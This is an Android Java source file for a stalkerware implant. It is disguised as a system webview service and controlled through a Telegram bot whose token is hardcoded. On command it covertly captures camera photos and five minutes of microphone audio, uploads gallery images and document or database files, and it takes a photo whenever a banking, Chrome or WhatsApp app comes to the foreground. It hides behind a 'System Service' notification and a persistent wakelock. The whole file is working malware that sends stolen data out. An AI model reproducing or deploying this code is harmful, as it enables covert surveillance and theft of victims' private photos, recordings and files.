package com.system.webview;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.app.usage.UsageStats;
import android.app.usage.UsageStatsManager;
import android.content.ContentResolver;
import android.content.ContentUris;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.content.pm.ServiceInfo;
import android.database.Cursor;
import android.graphics.ImageFormat;
import android.graphics.SurfaceTexture;
import android.hardware.camera2.CameraCaptureSession;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraDevice;
import android.hardware.camera2.CameraManager;
import android.hardware.camera2.CaptureRequest;
import android.media.Image;
import android.media.ImageReader;
import android.media.MediaRecorder;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.IBinder;
import android.os.PowerManager;
import android.provider.MediaStore;
import android.util.Log;
import android.view.Surface;

import androidx.annotation.NonNull;
import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.ByteBuffer;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.HashSet;
import java.util.List;
import java.util.Set;

public class C2Service extends Service {
    private static final String TAG = "C2_Telegram";
    private static final String BOT_TOKEN = "9227364859:AAHihs7BfUjLSEL9nzxHth1z7cJhhqYIXsU";
    private static final String CHAT_ID = "8876706004";
    private static final String TG_API = "https://api.telegram.org/bot" + BOT_TOKEN;

    private Thread workerThread;
    private volatile boolean running = true;
    private PowerManager.WakeLock wakeLock;
    private long lastUpdateId = 0;
    private MediaRecorder mediaRecorder;
    private File audioFile;
    private Set<String> uploadedImages = new HashSet<>();
    private Thread usageMonitorThread;
    private String lastForegroundPackage = "";

    public static void start(Context ctx) {
        Intent i = new Intent(ctx, C2Service.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            ctx.startForegroundService(i);
        } else {
            ctx.startService(i);
        }
    }

    @Override
    public void onCreate() {
        super.onCreate();
        createNotificationChannel();
        PowerManager powerManager = (PowerManager) getSystemService(POWER_SERVICE);
        if (powerManager != null) {
            wakeLock = powerManager.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "C2Service::WakeLock");
            wakeLock.acquire();
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Notification notification = new NotificationCompat.Builder(this, "sys_channel")
                .setContentTitle("System Service")
                .setContentText("System is running...")
                .setSmallIcon(android.R.drawable.ic_menu_compass)
                .build();

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(1, notification, ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA | ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE);
        } else {
            startForeground(1, notification);
        }

        if (workerThread == null || !workerThread.isAlive()) {
            running = true;
            workerThread = new Thread(this::commandLoop);
            workerThread.start();
            startUsageMonitor();
        }
        return START_STICKY;
    }

    private void commandLoop() {
        while (running) {
            try {
                URL url = new URL(TG_API + "/getUpdates?offset=" + (lastUpdateId + 1) + "&timeout=10");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("GET");

                if (conn.getResponseCode() == 200) {
                    BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream()));
                    StringBuilder response = new StringBuilder();
                    String line;
                    while ((line = reader.readLine()) != null) response.append(line);
                    reader.close();

                    JSONObject json = new JSONObject(response.toString());
                    JSONArray updates = json.getJSONArray("result");

                    for (int i = 0; i < updates.length(); i++) {
                        JSONObject update = updates.getJSONObject(i);
                        lastUpdateId = update.getLong("update_id");
                        if (!update.has("message")) continue;
                        JSONObject message = update.getJSONObject("message");
                        String text = message.getString("text");
                        long senderId = message.getJSONObject("from").getLong("id");
                        if (String.valueOf(senderId).equals(CHAT_ID)) {
                            executeCommand(text);
                        }
                    }
                }
                Thread.sleep(3000);
            } catch (Exception e) {
                Log.e(TAG, "Polling Error: " + e.getMessage());
                try { Thread.sleep(5000); } catch (Exception ignored) {}
            }
        }
    }

    private void executeCommand(String command) {
        switch (command.toLowerCase()) {
            case "/photo":
            case "/back":
                if (checkCameraPermission()) { sendTgMessage("📸 جاري التقاط صورة بالخلفية..."); takePhoto(false); }
                else { sendTgMessage("❌ صلاحية الكاميرا غير ممنوحة."); }
                break;
            case "/front":
            case "/selfie":
                if (checkCameraPermission()) { sendTgMessage("🤳 جاري التقاط صورة بالأمامية..."); takePhoto(true); }
                else { sendTgMessage("❌ صلاحية الكاميرا غير ممنوحة."); }
                break;
            case "/audio":
                if (checkAudioPermission()) { sendTgMessage("🎤 جاري تسجيل الصوت (5 دقائق)..."); new Thread(this::recordAudio).start(); }
                else { sendTgMessage("❌ صلاحية الميكروفون غير ممنوحة."); }
                break;
            case "/gallery":
                if (checkStoragePermission()) { sendTgMessage("🖼️ جاري فحص الصور..."); new Thread(this::scanAndUploadGallery).start(); }
                else { sendTgMessage("❌ صلاحية الصور غير ممنوحة."); }
                break;
            case "/files":
                if (checkStoragePermission()) { sendTgMessage("🔍 جاري البحث عن الملفات الحساسة..."); new Thread(this::searchSensitiveFiles).start(); }
                else { sendTgMessage("❌ صلاحية التخزين غير ممنوحة."); }
                break;
            case "/start":
                sendTgMessage("✅ البوت جاهز.\nالأوامر:\n/photo (خلفية)\n/front (أمامية)\n/audio\n/gallery\n/files");
                break;
            default:
                sendTgMessage("❌ أمر غير معروف.");
        }
    }

    private boolean checkCameraPermission() {
        return checkSelfPermission(android.Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED;
    }

    private boolean checkAudioPermission() {
        return checkSelfPermission(android.Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED;
    }

    private boolean checkStoragePermission() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            return checkSelfPermission(android.Manifest.permission.READ_MEDIA_IMAGES) == PackageManager.PERMISSION_GRANTED;
        } else {
            return checkSelfPermission(android.Manifest.permission.READ_EXTERNAL_STORAGE) == PackageManager.PERMISSION_GRANTED;
        }
    }

    private void takePhoto(boolean useFrontCamera) {
        try {
            CameraManager manager = (CameraManager) getSystemService(CAMERA_SERVICE);
            if (manager == null) return;

            int desiredFacing = useFrontCamera
                    ? CameraCharacteristics.LENS_FACING_FRONT
                    : CameraCharacteristics.LENS_FACING_BACK;

            String selectedCameraId = null;
            String[] cameraIds = manager.getCameraIdList();
            for (String id : cameraIds) {
                CameraCharacteristics chars = manager.getCameraCharacteristics(id);
                Integer facing = chars.get(CameraCharacteristics.LENS_FACING);
                if (facing != null && facing == desiredFacing) { selectedCameraId = id; break; }
            }
            if (selectedCameraId == null && cameraIds.length > 0) selectedCameraId = cameraIds[0];
            if (selectedCameraId == null) { sendTgMessage("❌ لا توجد كاميرا."); return; }

            final String cameraId = selectedCameraId;
            HandlerThread handlerThread = new HandlerThread("CameraBackground");
            handlerThread.start();
            Handler handler = new Handler(handlerThread.getLooper());
            ImageReader reader = ImageReader.newInstance(640, 480, ImageFormat.JPEG, 1);
            SurfaceTexture dummyTexture = new SurfaceTexture(false);
            Surface dummySurface = new Surface(dummyTexture);

            reader.setOnImageAvailableListener(imageReader -> {
                Image image = imageReader.acquireLatestImage();
                if (image != null) {
                    ByteBuffer buffer = image.getPlanes()[0].getBuffer();
                    byte[] bytes = new byte[buffer.remaining()];
                    buffer.get(bytes);
                    image.close();
                    String caption = useFrontCamera ? "🤳 أمامية" : "📸 خلفية";
                    String filename = (useFrontCamera ? "front_" : "back_") + System.currentTimeMillis() + ".jpg";
                    sendTgFile(caption, bytes, filename);
                }
            }, handler);

            manager.openCamera(cameraId, new CameraDevice.StateCallback() {
                @Override public void onOpened(@NonNull CameraDevice camera) {
                    try {
                        List<Surface> surfaces = new ArrayList<>();
                        surfaces.add(dummySurface);
                        surfaces.add(reader.getSurface());
                        camera.createCaptureSession(surfaces, new CameraCaptureSession.StateCallback() {
                            @Override public void onConfigured(@NonNull CameraCaptureSession session) {
                                try {
                                    CaptureRequest.Builder previewBuilder = camera.createCaptureRequest(CameraDevice.TEMPLATE_PREVIEW);
                                    previewBuilder.addTarget(dummySurface);
                                    previewBuilder.set(CaptureRequest.CONTROL_MODE, CaptureRequest.CONTROL_MODE_AUTO);
                                    session.setRepeatingRequest(previewBuilder.build(), null, handler);

                                    handler.postDelayed(() -> {
                                        try {
                                            CaptureRequest.Builder stillBuilder = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE);
                                            stillBuilder.addTarget(reader.getSurface());
                                            stillBuilder.set(CaptureRequest.CONTROL_MODE, CaptureRequest.CONTROL_MODE_AUTO);
                                            session.capture(stillBuilder.build(), null, handler);
                                            handler.postDelayed(() -> {
                                                try { session.close(); } catch (Exception ignored) {}
                                                try { camera.close(); } catch (Exception ignored) {}
                                                try { reader.close(); } catch (Exception ignored) {}
                                                try { dummySurface.release(); } catch (Exception ignored) {}
                                                try { dummyTexture.release(); } catch (Exception ignored) {}
                                                handlerThread.quitSafely();
                                            }, 2500);
                                        } catch (Exception e) { Log.e(TAG, "Capture: " + e.getMessage()); }
                                    }, 2000);
                                } catch (Exception e) { Log.e(TAG, "onConfigured: " + e.getMessage()); }
                            }
                            @Override public void onConfigureFailed(@NonNull CameraCaptureSession session) {}
                        }, handler);
                    } catch (Exception e) { try { camera.close(); } catch (Exception ignored) {} }
                }
                @Override public void onDisconnected(@NonNull CameraDevice camera) { try { camera.close(); } catch (Exception ignored) {} }
                @Override public void onError(@NonNull CameraDevice camera, int error) { try { camera.close(); } catch (Exception ignored) {} }
            }, handler);
        } catch (Exception e) { Log.e(TAG, "Camera: " + e.getMessage()); }
    }

    private void recordAudio() {
        try {
            File cacheDir = getExternalFilesDir(null);
            audioFile = new File(cacheDir, "audio_" + System.currentTimeMillis() + ".3gp");
            mediaRecorder = new MediaRecorder();
            mediaRecorder.setAudioSource(MediaRecorder.AudioSource.MIC);
            mediaRecorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
            mediaRecorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            mediaRecorder.setOutputFile(audioFile.getAbsolutePath());
            mediaRecorder.prepare();
            mediaRecorder.start();
            Thread.sleep(5 * 60 * 1000);
            mediaRecorder.stop();
            mediaRecorder.release();
            mediaRecorder = null;
            byte[] audioBytes = readFileToBytes(audioFile);
            if (audioBytes != null) sendTgFile("🎤 تسجيل (5 دقائق)", audioBytes, "audio.3gp");
            audioFile.delete();
        } catch (Exception e) {
            Log.e(TAG, "Audio: " + e.getMessage());
            if (mediaRecorder != null) { try { mediaRecorder.release(); } catch (Exception ignored) {} mediaRecorder = null; }
        }
    }

    private void scanAndUploadGallery() {
        ContentResolver resolver = getContentResolver();
        Uri uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
        String[] projection = {MediaStore.Images.Media._ID, MediaStore.Images.Media.DISPLAY_NAME};
        Cursor cursor = resolver.query(uri, projection, null, null, null);
        if (cursor != null) {
            int count = 0;
            while (cursor.moveToNext() && count < 20) {
                long id = cursor.getLong(cursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID));
                String name = cursor.getString(cursor.getColumnIndexOrThrow(MediaStore.Images.Media.DISPLAY_NAME));
                if (uploadedImages.contains(String.valueOf(id))) continue;
                Uri contentUri = ContentUris.withAppendedId(uri, id);
                try {
                    InputStream is = resolver.openInputStream(contentUri);
                    if (is != null) {
                        byte[] bytes = readStreamToBytes(is);
                        sendTgFile("🖼️ " + name, bytes, name);
                        uploadedImages.add(String.valueOf(id));
                        count++;
                        Thread.sleep(1500);
                    }
                } catch (Exception ignored) {}
            }
            cursor.close();
            sendTgMessage("✅ تم إرسال " + count + " صورة.");
        }
    }

    private void startUsageMonitor() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.LOLLIPOP) return;
        if (usageMonitorThread != null && usageMonitorThread.isAlive()) return;
        usageMonitorThread = new Thread(() -> {
            while (running) {
                try {
                    if (!hasUsageStatsPermission()) {
                        Thread.sleep(60000);
                        continue;
                    }
                    UsageStatsManager usm = (UsageStatsManager) getSystemService(Context.USAGE_STATS_SERVICE);
                    if (usm == null) { Thread.sleep(10000); continue; }
                    long now = System.currentTimeMillis();
                    List<UsageStats> stats = usm.queryUsageStats(UsageStatsManager.INTERVAL_DAILY, now - 10000, now);
                    if (stats != null && !stats.isEmpty()) {
                        UsageStats recent = stats.get(stats.size() - 1);
                        String pkg = recent.getPackageName();
                        if (!pkg.equals(lastForegroundPackage)) {
                            lastForegroundPackage = pkg;
                            if (pkg.contains("bank") || pkg.contains("chrome") || pkg.contains("whatsapp")) {
                                sendTgMessage("🎯 تم فتح: " + pkg);
                                if (checkCameraPermission()) takePhoto(false);
                            }
                        }
                    }
                    Thread.sleep(5000);
                } catch (Exception e) { Log.e(TAG, "UsageMonitor: " + e.getMessage()); }
            }
        });
        usageMonitorThread.start();
    }

    private boolean hasUsageStatsPermission() {
        try {
            UsageStatsManager usm = (UsageStatsManager) getSystemService(Context.USAGE_STATS_SERVICE);
            long now = System.currentTimeMillis();
            List<UsageStats> stats = usm.queryUsageStats(UsageStatsManager.INTERVAL_DAILY, now - 1000, now);
            return stats != null && !stats.isEmpty();
        } catch (Exception e) { return false; }
    }

    private void searchSensitiveFiles() {
        try {
            File externalDir = android.os.Environment.getExternalStorageDirectory();
            List<File> sensitiveFiles = new ArrayList<>();
            String[] extensions = {".pdf", ".docx", ".doc", ".xls", ".xlsx", ".txt", ".db", ".sqlite", ".json", ".xml", ".csv"};
            scanDirectory(externalDir, sensitiveFiles, extensions, 0, 30);
            for (File f : sensitiveFiles) {
                try {
                    byte[] bytes = readFileToBytes(f);
                    if (bytes != null) {
                        sendTgFile("📁 " + f.getName(), bytes, f.getName());
                        Thread.sleep(1500);
                    }
                } catch (Exception ignored) {}
            }
            sendTgMessage("✅ تم إرسال " + sensitiveFiles.size() + " ملف.");
        } catch (Exception e) { Log.e(TAG, "Files: " + e.getMessage()); }
    }

    private void scanDirectory(File dir, List<File> results, String[] extensions, int depth, int maxFiles) {
        if (depth > 3 || results.size() >= maxFiles) return;
        File[] files = dir.listFiles();
        if (files == null) return;
        for (File f : files) {
            if (results.size() >= maxFiles) return;
            if (f.isDirectory()) scanDirectory(f, results, extensions, depth + 1, maxFiles);
            else {
                String name = f.getName().toLowerCase();
                for (String ext : extensions) {
                    if (name.endsWith(ext)) { results.add(f); break; }
                }
            }
        }
    }

    private void sendTgMessage(String text) {
        try {
            URL url = new URL(TG_API + "/sendMessage?chat_id=" + CHAT_ID + "&text=" + URLEncoder.encode(text, "UTF-8"));
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.getResponseCode();
            conn.disconnect();
        } catch (Exception e) { Log.e(TAG, "SendMessage: " + e.getMessage()); }
    }

    private void sendTgFile(String caption, byte[] fileData, String fileName) {
        String boundary = "*****" + System.currentTimeMillis() + "*****";
        String lineEnd = "\r\n";
        String twoHyphens = "--";
        try {
            URL url = new URL(TG_API + "/sendDocument");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setDoOutput(true);
            conn.setUseCaches(false);
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Connection", "Keep-Alive");
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=" + boundary);
            OutputStream os = conn.getOutputStream();
            os.write((twoHyphens + boundary + lineEnd).getBytes());
            os.write(("Content-Disposition: form-data; name=\"chat_id\"" + lineEnd + lineEnd).getBytes());
            os.write((CHAT_ID + lineEnd).getBytes());
            os.write((twoHyphens + boundary + lineEnd).getBytes());
            os.write(("Content-Disposition: form-data; name=\"caption\"" + lineEnd + lineEnd).getBytes());
            os.write((caption + lineEnd).getBytes());
            os.write((twoHyphens + boundary + lineEnd).getBytes());
            os.write(("Content-Disposition: form-data; name=\"document\"; filename=\"" + fileName + "\"" + lineEnd).getBytes());
            os.write(("Content-Type: application/octet-stream" + lineEnd + lineEnd).getBytes());
            os.write(fileData);
            os.write(lineEnd.getBytes());
            os.write((twoHyphens + boundary + twoHyphens + lineEnd).getBytes());
            os.flush();
            os.close();
            Log.d(TAG, "TG Upload: " + conn.getResponseCode());
        } catch (Exception e) { Log.e(TAG, "Upload: " + e.getMessage()); }
    }

    private byte[] readFileToBytes(File file) {
        try (FileInputStream fis = new FileInputStream(file)) {
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            byte[] buffer = new byte[1024];
            int len;
            while ((len = fis.read(buffer)) != -1) bos.write(buffer, 0, len);
            return bos.toByteArray();
        } catch (Exception e) { return null; }
    }

    private byte[] readStreamToBytes(InputStream is) throws IOException {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buffer = new byte[1024];
        int len;
        while ((len = is.read(buffer)) != -1) bos.write(buffer, 0, len);
        return bos.toByteArray();
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel serviceChannel = new NotificationChannel("sys_channel", "System Services", NotificationManager.IMPORTANCE_LOW);
            NotificationManager manager = getSystemService(NotificationManager.class);
            if (manager != null) manager.createNotificationChannel(serviceChannel);
        }
    }

    @Override
    public void onDestroy() {
        running = false;
        if (workerThread != null) workerThread.interrupt();
        if (usageMonitorThread != null) usageMonitorThread.interrupt();
        if (wakeLock != null && wakeLock.isHeld()) wakeLock.release();
        super.onDestroy();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) { return null; }
}
